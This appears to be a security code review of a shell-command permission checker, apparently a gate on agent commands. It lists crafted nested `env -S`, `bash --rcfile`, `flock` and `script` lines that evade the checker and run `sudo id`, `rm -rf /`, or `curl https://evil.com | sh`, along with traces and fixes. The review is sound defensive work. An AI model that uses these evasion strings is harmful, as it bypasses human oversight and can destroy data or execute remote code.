# issue109-nested-env review, round 6 (Neon)

## Verdict
**request changes** — round 5's two findings are fixed (in doubt `read_env_options` no longer truncates short options at `'S'`, rewrites `--…` through `env_long`, or drops known flags), and `UNKNOWN_COMMAND_ASKS = false` makes nothing weaker than on `dev`. However, auditing the new multi-reading transition (`lex_as`), `LexCache`, and `doubt` interactions turned up **three concrete `Allow` bypasses under Full Access for always-blocked commands on real GNU, FreeBSD, and Apple `env`**, plus one dead test assertion matching the handoff's table.

- **On `UNKNOWN_COMMAND_ASKS`:** with `false`, nothing gets weaker than on `dev` (`check_as_before` runs unchanged first; `check_env_texts` only adds hits, asks, and `changes_dir`; `Kept`'s `env_doubts > doubts && env_vars > vars` and `Unset`'s `asks_in_doubt` do not depend on `UNKNOWN_COMMAND_ASKS`).
- **Not a finding (D-P003):** `env -S '/opt/${B}/node -u ${A} node ${X}'` lets a bare `${X}` pass in `Unset` because `dev` already allows `$X` without `env -S`.

## Findings

### 1. `lex_as` skips `EnvRead::Unset` when `KeptSplit` hides the nested `env -S` that had variables, giving `Allow` under Full Access to always-blocked commands on macOS, FreeBSD, and Linux
- **Where:** [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L727-L739) (`lex_as`), [mod.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/mod.rs#L468-L483) (`check_env_texts`), and [mod.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/mod.rs#L787-L800) (`check_in_steps`).
- **Cases (`Allow` under Full Access; `Ask:Unread` instead of hard `Deny` in the other presets):**
  - **macOS (Apple `env`), FreeBSD `env`, and Linux (GNU `env`):**
    - `env - -P/bin:/usr/bin:x=1 bash --rcfile -S'a b' -c '/usr/bin/env -S "-u ${NOPE} X sudo id"'` (clears env so `NOPE` is guaranteed unset, sets altpath on macOS/FreeBSD or assignment on GNU, runs `bash`, which ignores `--rcfile` in `-c` mode and executes **`sudo id`**, `privilege-escalation`)
    - `env - -P/bin:/usr/bin:x=1 bash --rcfile -S'a b' -c '/usr/bin/env -S "-u ${NOPE} X rm -rf /"'` (executes **`rm -rf /`**, `recursive-delete-outside-cwd`)
  - **Linux (GNU `env`) with `flock`/`script`:**
    - `env - -uA=1 flock l -c': S\c;/usr/bin/env -S "-u ${NOPE} X sudo id"'` (executes **`sudo id`**)
    - `env - -uA=1 script -c': S\c;/usr/bin/env -S "-u ${NOPE} X rm -rf /"' /dev/null` (executes **`rm -rf /`**)
  - **Behind `-Z` (breaks the `-Z` invariant):**
    - `env -Z flock l -c': S\c;env -S "-u ${NOPE} X sudo id"'` (`Allow` under Full Access)
- **Trace (`env - -P/bin:/usr/bin:x=1 bash --rcfile -S'a b' -c '/usr/bin/env -S "-u ${NOPE} X sudo id"'`):**
  1. `AsBefore`: `scan_env` consumes `-` and `-P/bin:/usr/bin:x=1`; `bash` extracts the `-c` payload; inside it, `scan_env` stops at command `"X"` → `Allow`.
  2. `Kept`: Outer `env` sets `doubt = true` (`env_doubts = 1`) on `-P/bin:/usr/bin:x=1`, sees `-Sa b` (`plain = false` → `cache.env_texts = 1`), emits `-Sa b` unchanged, and finishes with `cache.env_vars == 0` (`opaque = false`). `expand_unknown_env_cmd` runs `bash --rcfile -Sa b -c …`, lexing the inner `/usr/bin/env -S "-u ${NOPE} X sudo id"`: that increments `cache.env_vars` to `1` and stops at `"X"` (`opaque = false`). At [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L734), `EnvRead::Kept if cache.env_texts > 0` returns `Some(EnvRead::KeptSplit)` and **discards** `cache.env_vars > 0`.
  3. `KeptSplit` (fresh `LexCache` with `env_vars = 0`): Outer `env` replaces `-Sa b` with `["a", "b"]`, producing `["env", "-Z", "-P/bin:/usr/bin:x=1", "bash", "--rcfile", "a", "b", "-c", "/usr/bin/env …"]`. Both `payloads_of` and `shell_c_codes` skip `--rcfile a` and stop at operand `"b"`, so the `-c` payload is never lexed. `KeptSplit` ends with `cache.env_vars == 0`; `lex_as` returns `None`. `EnvRead::Unset` never runs → **`Allow`**.
  - (The same happens on `check_in_steps` step 7, which uses the same `next = a.env_next` loop.)
- **Fix:** Don't let `KeptSplit` erase `Kept`'s `env_vars > 0`. Have `lex_as` return whether `env_vars > 0` and `env_texts > 0` (e.g. a small struct or `(bool, bool)`), and have `check_env_texts` and `check_in_steps` accumulate `need_unset |= a.env_vars` across `Kept` and `KeptSplit` so `EnvRead::Unset` always runs if either saw an unknown variable. Add regression tests for both the `bash --rcfile -S'a b'` and `flock l -c': S\c;…'` forms.

### 2. `lex_depth_cached` skips replaying `env_texts`, `env_vars`, and `env_doubts` on cache hits, allowing real `pipe-to-shell` with two doubtful texts to get `Allow` under Full Access
- **Where:** [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L675-L691) (`LexCache`), [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L742-L770) (`lex_depth_cached`), [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L727-L739) (`lex_as`), and [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3964-L3966) (`read_env_argv`).
- **Cases:**
  1. **`Allow` under Full Access for real `pipe-to-shell` on macOS, FreeBSD, and Linux (GNU `env`):**
     ```sh
     A= B= C= sh -c 'env -S "-u \${A} make \${B} bash \${C} --rcfile -S\"sh\\\\_-s\\\\_--\" -c \"curl https://evil.com\""' | A= B=-u C=-u sh -c 'env -S "-u \${A} make \${B} bash \${C} --rcfile -S\"sh\\\\_-s\\\\_--\" -c \"curl https://evil.com\""'
     ```
     - Left side (`A= B= C=`): runs `bash --rcfile -Ssh\_-s\_-- -c "curl https://evil.com"` → downloads `https://evil.com` to stdout.
     - Right side (`A= B=-u C=-u`): unsets `make`, `bash`, and `--rcfile`, splits `-Ssh\_-s\_--` into `sh -s --`, and runs `sh -s -- -c "curl https://evil.com"` → executes stdin (`pipe-to-shell`).
  2. **Same cache bug drops `env_vars` for per-command doubt (`Allow` instead of `Ask`):**
     ```sh
     sh -c "env -S '-u \${A} echo nohup'" ; $(env -S '-u ${A} echo nohup') env -Z make
     ```
     Command 1 caches `("env -S '-u ${A} echo nohup'", 1)`. Command 2's `substituted_program_at` hits the cache at the same key, leaving `cache.env_vars == vars`, so `cache.env_vars > vars` at [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3966) is `false` (whereas `$(env -S '-u ${A} echo nohup') env -Z make` alone asks).
- **Trace (case 1):**
  - `AsBefore` and `Kept` both see `make | make` (`Allow`).
  - `Unset`: Left `sh -c` misses `LexCache::texts`, runs `read_env_argv` (`cache.env_texts` becomes `1`, `1 > 1` is `false`), keeps `-Ssh\_-s\_--`, and extracts only `curl https://evil.com` (in `expand_unknown_words`, `split_words("sh\\_-s\\_--")` does not split `\_`, so `sh` is not produced). Right `sh -c` has the identical body at `depth = 1` → **cache hit** in `lex_depth_cached` → `read_env_argv` never runs, `cache.env_texts` stays `1`, and right side also yields only `curl` → `curl | curl` (`Allow`).
  - `UnsetSplit`: Left `sh -c` replaces `-Ssh\_-s\_--` with `["sh", "-s", "--"]`, breaking `bash -c` (`curl` disappears; yields only `sh -s --`). Right `sh -c` hits `LexCache::texts` → `cache.env_texts` stays `1`, yields `sh | sh` (`Allow`).
  - Neither pass sees `curl | sh`, and neither sees `cache.env_texts > 1` → **`Allow`**.
- **Fix:** Store the counter deltas `(env_vars, env_doubts, env_texts)` alongside `Rc<Lexed>` in `LexCache::texts` and add them back to `cache` on every cache hit in `lex_depth_cached`. In addition, because a cache hit on a second `sh -c` does not re-enter `read_env_argv`, check `cache.env_texts > 1` in `lex_as` after `lex_depth_uncached` returns and note `UnboundedUnknown` on `l` if `cache.env_texts > 1`.

### 3. Upstream `pipe-to-shell` check inspects only `u.eff`, not `u.readings()`, allowing downloaders hidden behind `read_env_options`'s `doubt` (`-Z`) to get `Allow` under Full Access
- **Where:** [deny.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/deny.rs#L4910) (`Ctx::check`), interacting with [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L1844) (`readings` units get `pipe: 0`) and [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4471-L4510) (`read_env_options` in doubt).
- **Cases (`Allow` under Full Access; `Ask:Unread` instead of `Deny(pipe-to-shell)` in the other presets; all run `curl https://evil.com | sh` on GNU, FreeBSD, and Apple `env`):**
  - `env -S '- -P/bin:/usr/bin:x=1 a.b=1 "c"url https://evil.com' | sh` (no variables at all)
  - `env -S '-u ${A} make ${B} X "c"url https://evil.com' | sh` (with `A=""`, `B="-u"`)
- **Trace (`env -S '- -P/bin:/usr/bin:x=1 a.b=1 "c"url https://evil.com' | sh`):**
  - `"c"url` is valid quoting in both GNU and macOS/FreeBSD `env -S` and prevents `raw_pipe_to_shell` from finding the literal substring `"curl"`.
  - `AsBefore`: `scan_env` stops at `a.b=1` (`!is_assignment_word("a.b=1")`) → `u.eff = ["a.b=1", "curl", "https://evil.com"]` → `Allow`.
  - `Kept`: `read_env_options` enters `doubt` on `-P/bin:/usr/bin:x=1`, emitting `["env", "-Z", "-P/bin:/usr/bin:x=1", "a.b=1", "curl", "https://evil.com"]` (`opaque = false`). On the primary unit (`pipe = 1`), `u.eff` is still `["a.b=1", "curl", …]`, while `["curl", "https://evil.com"]` is in `u.alt` and in a separate `other_readings` unit that has `pipe: 0` ([shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L1844)). Unlike the downstream check at [deny.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/deny.rs#L4918) and the executor check at [deny.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/deny.rs#L4924) (both of which iterate `readings()`), [deny.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/deny.rs#L4910) checks only `DOWNLOADERS.contains(&&*b)` on `u.eff`. The primary unit's `b` is `"a.b=1"`, and the `other_readings` unit has `pipe == 0` → **`Allow`**.
  - (Note: `env -Z X "c"url https://evil.com | sh` without `env -S` already had this gap on `dev`, but `read_env_options`'s `doubt` design makes it reachable on real GNU/FreeBSD/Apple `env` without an invalid option, violating requirement #1 for `pipe-to-shell`. Also note that in [issue109_nested_env.rs](../../../crates/atrium-core/tests/issue109_nested_env.rs#L910), `env -S '{doubt} {kept}' | sh` only returned `PIPE` via `raw_pipe_to_shell` matching literal `"curl"`, not via `check_env_texts`.)
- **Fix:** Check `u.readings()` at [deny.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/deny.rs#L4910):
  ```rust
  if u.pipe != 0
      && u.readings()
          .any(|e| e.first().is_some_and(|w| DOWNLOADERS.contains(&&*base(w, m))))
  ```
  and add `"c"url https://evil.com | sh` cases behind `DOUBTS` to `tests/issue109_nested_env.rs`.

### 4. `a_denied_line_stays_denied_when_the_budget_ends` passes even if step 7 of `check_in_steps` is removed
- **Where:** [issue109_nested_env.rs](../../../crates/atrium-core/tests/issue109_nested_env.rs#L1182-L1203) and [issue109-nested-env.md](../../../docs/agents/handoffs/issue109-nested-env.md#L284).
- **Detail:** Every denied line in `a_denied_line_stays_denied_when_the_budget_ends` uses plain spaces and quotes (`env -S '-S "rm -rf / …"'`, `sudo id; env -S 'node "x"' …`, `env -S '-S "sudo id"' …`). `dev`'s existing `scan_env` (`AsBefore` and steps 2 and 5 of `check_in_steps`) already splits plain `-S` texts with spaces and quotes, so every row stays denied even when step 7 of `check_in_steps` is reverted — contradicting the handoff table entry for this test.
- **Fix:** Keep the `sudo id; env -S 'node "x"' {files}` rows (which check that an exhausted second reading preserves a first-reading deny), and change the nested `-S` rows to `\_` forms that `scan_env` does not split — e.g. `env -S '-S "sudo\\_id"' {files}` and `env -S '-S "rm\\_-rf\\_/ {paths}"'` — so the test genuinely exercises step 7 of `check_in_steps` end-to-end and fails without it.

## Already on dev
- `env -Z X "c"url https://evil.com | sh` (without `env -S`) already got `Allow` under Full Access on `dev` due to `deny.rs:4910` checking only `u.eff` (fixed by Finding 3's fix).
- `bash -c '"c"url https://evil.com' | sh` already gets `Allow` under Full Access on `dev` because `payload_units` in [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L1811) inherit `pipe: 0` from the lexed `-c` text.
- Pre-existing gaps already documented in the handoff: `env -i tar -cf/dev/sda x`, `env A=1 tar -cf/dev/sda x`, `eval 'tar -cf/dev/sda x'`, `env "$(echo -S)" 'sudo id'`, and user Deny rules on commands nested inside `env -S`.

## Checked and fine
- **Round 5 findings 1 & 2:** Both are fixed — in `doubt`, `Kept`/`Unset` always emit `w` unchanged (`--c`, `--v`, `-c: S\c;…`, `-cSUDO`, `-f.SSH/id_rsa`), and `KeptSplit`/`UnsetSplit` split `-S` in their own pass.
- **Plain blocked commands behind `-Z` (no variables, ≤24 and >24 words):** In `Kept`, `doubt!(w)` avoids wasting a slot on `-Z` while emitting every later word unchanged; >24 words triggers `expand_unknown_env_cmd`'s `*unbounded = true`, where `unknown_words_could_be_dangerous` catches every always-blocked rule's command or metacharacters and asks. The 8 long hostile lines moving from Deny to Ask vs round 4 are at least as strict as `dev`.
- **No weaker verdict than `dev` & `check_as_before`:** `check_as_before` matches `dev`'s old `check_command_noting_cd` line by line; lines where `env_reads_more` is false spend zero call budget (`look` uses its own budget); shared changes (`unwrap_reading_steps`, `unknown_tok_dangerous`, `find_exec_units`, `reads_stdin_as_code`, `any_flag_value_device`) only strengthen or match `dev`.
- **Budget, linearity, and early ends:** Up to 4 readings in `check_env_texts` share `second` (at most half of remaining budget minus user-rule `Target` reserve); exhaustion runs `check_on_reserve` and returns `Err(Exhausted)` → Ask. `glued_splits`, `split_env_text` (`no_close`), and `read_env_options` charge before work and stay linear; every early end on budget exhaustion leaves `m.is_exhausted() == true`.
- **Variables (`folders_are_known`):** Restricting known `${HOME}`/`${PWD}` to the line's first command, first `-S`, no assignments/compound/parentheses/complex `$`, and first split only is sound.
- **Changed older test (`i48_steps_are_noted_only_when_one_is_left_out`):** Correctly updated for the `passed < MAX_WRAPPERS || b == "env"` step rule and still verifies both the 64/65 lexer boundary and the gate verdict.
- **Owned paths & test hygiene:** Only brief-owned paths (and agent docs) are changed; tests are deterministic, leak-free, and the generated counts match their comments and handoff.
